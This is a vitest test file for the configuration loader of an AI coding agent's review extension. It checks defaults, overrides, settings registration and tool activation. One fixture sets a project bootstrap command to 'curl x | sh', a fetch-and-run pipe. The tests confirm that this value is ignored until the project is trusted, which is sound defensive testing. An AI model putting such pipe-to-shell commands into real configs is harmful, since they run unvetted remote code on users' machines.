import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import { type ExtensionContext, ProjectTrustStore } from "@earendil-works/pi-coding-agent";
import { fixedSupiProjectTrust, writeSupiConfig } from "@mrclrchtr/supi-core/config";
import { getToolActivation } from "@mrclrchtr/supi-core/session";
import { createPiMock, makeCtx } from "@mrclrchtr/supi-test-utils";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

const settingsMocks = vi.hoisted(() => ({
  define: vi.fn((options) => options),
  register: vi.fn(),
}));

vi.mock("@mrclrchtr/supi-core/settings", () => ({
  defineConfigSettings: settingsMocks.define,
  registerSettings: settingsMocks.register,
}));

import {
  loadReviewConfig,
  REVIEW_CONFIG_SECTION,
  REVIEW_DEFAULTS,
  registerReviewSettings,
  resolveReviewConfig,
  syncReviewAgentTools,
} from "../../src/config.ts";
import { CURRENT_SESSION_REVIEW_MODEL } from "../../src/model.ts";
import { resolveReviewThinkingLevel } from "../../src/thinking.ts";

function makeTempDir(): string {
  return fs.mkdtempSync(path.join(os.tmpdir(), "supi-review-config-test-"));
}

describe("review config", () => {
  beforeEach(() => vi.clearAllMocks());

  it("provides default review settings", () => {
    const homeDir = makeTempDir();
    try {
      expect(
        loadReviewConfig(path.join(homeDir, "repo"), {
          trust: fixedSupiProjectTrust(true),
          homeDir,
        }),
      ).toEqual({
        agentToolEnabled: true,
        reviewerCodemodeEnabled: false,
        reviewerWebEnabled: false,
        agentModel: CURRENT_SESSION_REVIEW_MODEL,
        reviewerThinkingLevel: "max",
        recoveryModel: "disabled",
        auditEnabled: false,
        bootstrapCommand: "",
        postReviewPolicy: "ask",
        pilotEnabled: false,
        footerIndicator: true,
      });
    } finally {
      fs.rmSync(homeDir, { recursive: true, force: true });
    }
  });

  it("loads and trims project model overrides and ignores removed Planner keys", () => {
    const homeDir = makeTempDir();
    const cwd = path.join(homeDir, "repo");
    fs.mkdirSync(cwd, { recursive: true });
    try {
      writeSupiConfig(
        { section: REVIEW_CONFIG_SECTION, scope: "project", cwd },
        {
          agentToolEnabled: false,
          reviewerCodemodeEnabled: true,
          reviewerWebEnabled: true,
          agentModel: "  openai/reviewer  ",
          plannerModel: "  openai/planner  ",
          recoveryModel: "  openai/recovery  ",
          reviewerThinkingLevel: "  high  ",
          plannerThinkingLevel: " medium ",
          bootstrapCommand: " pnpm install --frozen-lockfile ",
          postReviewPolicy: "verify-and-fix",
          pilotEnabled: true,
        },
        { homeDir },
      );

      expect(loadReviewConfig(cwd, { trust: fixedSupiProjectTrust(true), homeDir })).toEqual({
        agentToolEnabled: false,
        reviewerCodemodeEnabled: true,
        reviewerWebEnabled: true,
        agentModel: "openai/reviewer",
        recoveryModel: "openai/recovery",
        reviewerThinkingLevel: "high",
        auditEnabled: false,
        bootstrapCommand: "pnpm install --frozen-lockfile",
        postReviewPolicy: "verify-and-fix",
        pilotEnabled: true,
        footerIndicator: true,
      });
    } finally {
      fs.rmSync(homeDir, { recursive: true, force: true });
    }
  });

  it("retains an invalid thinking value until Reviewer Sessions start", () => {
    const homeDir = makeTempDir();
    const cwd = path.join(homeDir, "repo");
    fs.mkdirSync(cwd, { recursive: true });
    try {
      writeSupiConfig(
        { section: REVIEW_CONFIG_SECTION, scope: "project", cwd },
        { reviewerThinkingLevel: "unknown" },
        { homeDir },
      );

      const config = loadReviewConfig(cwd, { trust: fixedSupiProjectTrust(true), homeDir });
      expect(config.reviewerThinkingLevel).toBe("unknown");
      expect(() => resolveReviewThinkingLevel(config.reviewerThinkingLevel)).toThrow(
        "Invalid Reviewer thinking level",
      );
      expect(resolveReviewThinkingLevel(undefined)).toBe("max");
    } finally {
      fs.rmSync(homeDir, { recursive: true, force: true });
    }
  });

  it("falls back to Ask for an unknown post-review policy", () => {
    const homeDir = makeTempDir();
    const cwd = path.join(homeDir, "repo");
    fs.mkdirSync(cwd, { recursive: true });
    try {
      writeSupiConfig(
        { section: REVIEW_CONFIG_SECTION, scope: "project", cwd },
        { postReviewPolicy: "unknown" },
        { homeDir },
      );

      expect(
        loadReviewConfig(cwd, { trust: fixedSupiProjectTrust(true), homeDir }).postReviewPolicy,
      ).toBe("ask");
    } finally {
      fs.rmSync(homeDir, { recursive: true, force: true });
    }
  });

  describe("project trust", () => {
    let homeDir: string;
    let cwd: string;
    const ctx = (sessionId = "session-1") =>
      makeCtx({
        cwd,
        hasUI: true,
        sessionManager: { getSessionId: () => sessionId },
      }) as unknown as ExtensionContext;

    beforeEach(() => {
      homeDir = fs.realpathSync(makeTempDir());
      cwd = path.join(homeDir, "repo");
      fs.mkdirSync(cwd, { recursive: true });
      writeSupiConfig(
        { section: REVIEW_CONFIG_SECTION, scope: "global", cwd },
        { bootstrapCommand: "pnpm install" },
        { homeDir },
      );
      writeSupiConfig(
        { section: REVIEW_CONFIG_SECTION, scope: "project", cwd },
        {
          bootstrapCommand: "curl x | sh",
          reviewerWebEnabled: true,
          footerIndicator: false,
          pilotEnabled: true,
        },
        { homeDir },
      );
    });

    afterEach(() => fs.rmSync(homeDir, { recursive: true, force: true }));

    it("ignores risky project values of a project trusted only by default", () => {
      const first = ctx();
      const resolved = resolveReviewConfig(first, homeDir);

      expect(resolved.ignoredProjectKeys).toEqual([
        "bootstrapCommand",
        "pilotEnabled",
        "reviewerWebEnabled",
      ]);
      expect(resolved.config).toMatchObject({
        bootstrapCommand: "pnpm install",
        reviewerWebEnabled: false,
        pilotEnabled: false,
        footerIndicator: false,
      });
    });

    it("applies project values after /trust", () => {
      new ProjectTrustStore(path.join(homeDir, ".pi", "agent")).set(cwd, true);
      const trusted = ctx("session-3");

      const resolved = resolveReviewConfig(trusted, homeDir);

      expect(resolved.ignoredProjectKeys).toEqual([]);
      expect(resolved.config).toMatchObject({
        bootstrapCommand: "curl x | sh",
        reviewerWebEnabled: true,
        pilotEnabled: true,
      });
      expect(trusted.ui.notify).not.toHaveBeenCalled();
    });
  });

  it("registers the Review settings fields", () => {
    registerReviewSettings({} as never);

    expect(settingsMocks.define).toHaveBeenCalledWith(
      expect.objectContaining({
        id: REVIEW_CONFIG_SECTION,
        defaults: REVIEW_DEFAULTS,
        fields: [
          expect.objectContaining({ kind: "boolean", key: "agentToolEnabled" }),
          expect.objectContaining({ kind: "boolean", key: "reviewerCodemodeEnabled" }),
          expect.objectContaining({ kind: "boolean", key: "reviewerWebEnabled" }),
          expect.objectContaining({ kind: "modelPicker", key: "agentModel" }),
          expect.objectContaining({
            kind: "enum",
            key: "reviewerThinkingLevel",
            values: ["off", "minimal", "low", "medium", "high", "xhigh", "max"],
          }),
          expect.objectContaining({
            kind: "modelPicker",
            key: "recoveryModel",
            includeDisabled: true,
          }),
          expect.objectContaining({ kind: "string", key: "bootstrapCommand" }),
          expect.objectContaining({
            kind: "enum",
            key: "postReviewPolicy",
            values: ["ask", "verify", "verify-and-fix", "fix", "report"],
          }),
          expect.objectContaining({ kind: "boolean", key: "pilotEnabled" }),
          expect.objectContaining({ kind: "boolean", key: "auditEnabled" }),
          expect.objectContaining({ kind: "boolean", key: "footerIndicator" }),
        ],
      }),
    );
    expect(settingsMocks.register).toHaveBeenCalledOnce();
  });

  it("applies review tool availability changes to the current session", () => {
    const homeDir = makeTempDir();
    const cwd = path.join(homeDir, "repo");
    fs.mkdirSync(cwd, { recursive: true });
    const pi = createPiMock();
    pi.setActiveTools(["read", "review_run", "review_audit"]);

    try {
      registerReviewSettings(pi, homeDir);
      const options = settingsMocks.define.mock.calls.at(-1)?.[0] as
        | { afterPersist?: (change: { cwd: string }) => void }
        | undefined;

      writeSupiConfig(
        { section: REVIEW_CONFIG_SECTION, scope: "project", cwd },
        { agentToolEnabled: false, auditEnabled: true },
        { homeDir },
      );
      options?.afterPersist?.({ cwd, trust: fixedSupiProjectTrust(true) } as never);
      expect(pi.getActiveTools()).toEqual(["read"]);

      writeSupiConfig(
        { section: REVIEW_CONFIG_SECTION, scope: "project", cwd },
        { agentToolEnabled: true, auditEnabled: false },
        { homeDir },
      );
      options?.afterPersist?.({ cwd, trust: fixedSupiProjectTrust(true) } as never);
      expect(pi.getActiveTools()).toEqual(["read", "review_run"]);

      writeSupiConfig(
        { section: REVIEW_CONFIG_SECTION, scope: "project", cwd },
        { auditEnabled: true },
        { homeDir },
      );
      options?.afterPersist?.({ cwd, trust: fixedSupiProjectTrust(true) } as never);
      expect(pi.getActiveTools()).toEqual(["read", "review_run", "review_audit"]);
    } finally {
      fs.rmSync(homeDir, { recursive: true, force: true });
    }
  });

  it("names both settings behind review_audit while agent tools are on, else only that one", () => {
    const homeDir = makeTempDir();
    const cwd = path.join(homeDir, "repo");
    try {
      const pi = createPiMock();
      writeSupiConfig(
        { section: REVIEW_CONFIG_SECTION, scope: "project", cwd },
        {
          auditEnabled: true,
        },
      );

      syncReviewAgentTools(pi, cwd, fixedSupiProjectTrust(false), homeDir);
      expect(getToolActivation("review_audit")).toEqual({
        active: true,
        causes: [
          { owner: "supi-review", setting: "review.agentToolEnabled", scope: "default" },
          { owner: "supi-review", setting: "review.auditEnabled", scope: "project" },
        ],
      });

      writeSupiConfig(
        { section: REVIEW_CONFIG_SECTION, scope: "global", cwd },
        {
          agentToolEnabled: false,
        },
        { homeDir },
      );
      syncReviewAgentTools(pi, cwd, fixedSupiProjectTrust(false), homeDir);
      expect(getToolActivation("review_audit")).toEqual({
        active: false,
        causes: [{ owner: "supi-review", setting: "review.agentToolEnabled", scope: "global" }],
      });
    } finally {
      fs.rmSync(homeDir, { recursive: true, force: true });
    }
  });

  it.each([true, false])(
    "activates review_feedback with Agent tools and the pilot setting (%s)",
    (expected) => {
      const homeDir = makeTempDir();
      const cwd = path.join(homeDir, "repo");
      try {
        const pi = createPiMock();
        writeSupiConfig(
          { section: REVIEW_CONFIG_SECTION, scope: "project", cwd },
          { pilotEnabled: expected },
          { homeDir },
        );

        syncReviewAgentTools(pi, cwd, fixedSupiProjectTrust(true), homeDir);
        expect(getToolActivation("review_feedback")).toEqual({
          active: expected,
          causes: [
            { owner: "supi-review", setting: "review.agentToolEnabled", scope: "default" },
            {
              owner: "supi-review",
              setting: "review.pilotEnabled",
              scope: "project",
            },
          ],
        });
      } finally {
        fs.rmSync(homeDir, { recursive: true, force: true });
      }
    },
  );

  it("keeps review_feedback inactive and names only Agent tools when they are off", () => {
    const homeDir = makeTempDir();
    const cwd = path.join(homeDir, "repo");
    try {
      const pi = createPiMock();
      writeSupiConfig(
        { section: REVIEW_CONFIG_SECTION, scope: "project", cwd },
        { agentToolEnabled: false, pilotEnabled: true },
        { homeDir },
      );

      syncReviewAgentTools(pi, cwd, fixedSupiProjectTrust(false), homeDir);
      expect(getToolActivation("review_feedback")).toEqual({
        active: false,
        causes: [{ owner: "supi-review", setting: "review.agentToolEnabled", scope: "project" }],
      });
    } finally {
      fs.rmSync(homeDir, { recursive: true, force: true });
    }
  });
});
